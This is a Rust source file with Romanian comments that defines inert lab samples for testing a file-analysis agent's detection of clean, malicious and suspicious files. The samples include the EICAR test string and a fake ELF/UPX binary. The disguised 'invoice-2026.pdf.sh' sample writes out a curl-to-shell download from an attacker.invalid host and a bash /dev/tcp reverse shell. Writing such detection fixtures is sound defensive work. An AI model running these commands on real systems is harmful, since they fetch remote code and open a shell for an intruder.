//! Probele de laborator pentru analiza fisierelor: o lista inchisa, cu cai
//! fixe in directorul demo al agentului. Toate sunt inerte: nu se executa
//! niciodata (mod 0644), domeniile sunt `.invalid` (nu se pot rezolva), iar
//! binarul nu este un program valid. EICAR este fisierul standard, inofensiv,
//! de test pentru antivirus; sirul se asambleaza la rulare.

use chrono::Utc;

/// O proba.
pub struct Sample {
    /// Identificatorul folosit de consola si CLI.
    pub id: &'static str,
    /// Calea relativa in directorul monitorizat.
    pub path: &'static str,
    /// Verdictul asteptat de la analiza agentului.
    pub expected: &'static str,
    content: fn() -> Vec<u8>,
}

impl Sample {
    /// Continutul probei.
    #[must_use]
    pub fn content(&self) -> Vec<u8> {
        (self.content)()
    }

    /// Calea unei injectari: numele de baza cu un sufix unic inaintea primei
    /// extensii (`data/q4-report-20261206T104151123.csv`, `invoice-2026-….pdf.sh`
    /// pastreaza extensia dubla). Fiecare apasare scrie un fisier NOU: o proba
    /// curata nu rescrie niciodata un fisier deja aprobat in baseline (care ar fi
    /// `unapproved_change`), iar una malitioasa sau suspecta este mereu o
    /// schimbare noua, chiar cu continut identic.
    #[must_use]
    pub fn unique_path(&self) -> String {
        unique_path_at(self.path, &Utc::now().format("%Y%m%dT%H%M%S%3f").to_string())
    }
}

/// Probele normale primesc momentul crearii: fiecare injectare este o
/// modificare noua, deci o analiza noua.
fn stamp() -> String {
    Utc::now().format("%Y-%m-%dT%H:%M:%SZ").to_string()
}

pub(crate) fn report() -> Vec<u8> {
    report_at(&stamp())
}

/// Raportul CSV cu un moment dat: fix pentru continutul unui stick, ca doua
/// conectari "la fel" sa aiba aceeasi radacina indiferent de secunda.
pub(crate) fn report_at(stamp: &str) -> Vec<u8> {
    format!(
        "region,quarter,revenue_eur,orders\nnorth,2026-Q4,120400,311\nsouth,2026-Q4,95210,264\nwest,2026-Q4,88730,240\n# exported {stamp}\n"
    )
    .into_bytes()
}

pub(crate) fn notes() -> Vec<u8> {
    notes_at(&stamp())
}

/// Notitele cu un moment dat (vezi [`report_at`]).
pub(crate) fn notes_at(stamp: &str) -> Vec<u8> {
    format!(
        "Weekly sync, {stamp}\n- release checklist reviewed\n- backup window moved to 02:00\n- next review on Monday\n"
    )
    .into_bytes()
}

pub(crate) fn eicar() -> Vec<u8> {
    [
        r"X5O!P%@AP[4\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
    ]
    .concat()
    .into_bytes()
}

pub(crate) fn disguised_script() -> Vec<u8> {
    b"#!/bin/sh\n\
# CyberTecka lab sample: inert text, never executed; .invalid hosts cannot resolve.\n\
curl -fsSL http://updates.attacker.invalid/stage2 | sh\n\
bash -i >& /dev/tcp/attacker.invalid/4444 0>&1\n"
        .to_vec()
}

fn masqueraded_binary() -> Vec<u8> {
    // Antetul ELF (fara campurile unui program real) urmat de marcajul UPX.
    let mut b = b"\x7fELF\x02\x01\x01\x00".to_vec();
    b.resize(64, 0);
    b.extend_from_slice(b"UPX!\0CyberTecka inert lab sample, not a program\0");
    b.extend_from_slice(stamp().as_bytes());
    b
}

/// Lista inchisa a probelor.
pub const SAMPLES: &[Sample] = &[
    Sample {
        id: "report",
        path: "data/q4-report.csv",
        expected: "clean",
        content: report,
    },
    Sample {
        id: "notes",
        path: "data/meeting-notes.txt",
        expected: "clean",
        content: notes,
    },
    Sample {
        id: "eicar",
        path: "data/eicar-test.txt",
        expected: "malicious",
        content: eicar,
    },
    Sample {
        id: "invoice_script",
        path: "data/invoice-2026.pdf.sh",
        expected: "malicious",
        content: disguised_script,
    },
    Sample {
        id: "masqueraded_binary",
        path: "data/records-backup.csv",
        expected: "suspicious",
        content: masqueraded_binary,
    },
];

/// `dir/nume.ext1.ext2` -> `dir/nume-<stamp>.ext1.ext2`.
fn unique_path_at(path: &str, stamp: &str) -> String {
    let (dir, file) = path.rsplit_once('/').map_or(("", path), |(d, f)| (d, f));
    let (stem, ext) = file.split_once('.').map_or((file, ""), |(s, e)| (s, e));
    let name = if ext.is_empty() { format!("{stem}-{stamp}") } else { format!("{stem}-{stamp}.{ext}") };
    if dir.is_empty() { name } else { format!("{dir}/{name}") }
}

/// Proba cu identificatorul dat.
#[must_use]
pub fn find(id: &str) -> Option<&'static Sample> {
    SAMPLES.iter().find(|s| s.id == id)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn unique_path_keeps_the_extensions() {
        assert_eq!(unique_path_at("data/q4-report.csv", "S"), "data/q4-report-S.csv");
        assert_eq!(unique_path_at("data/invoice-2026.pdf.sh", "S"), "data/invoice-2026-S.pdf.sh");
        assert_eq!(unique_path_at("notes", "S"), "notes-S");
    }
}
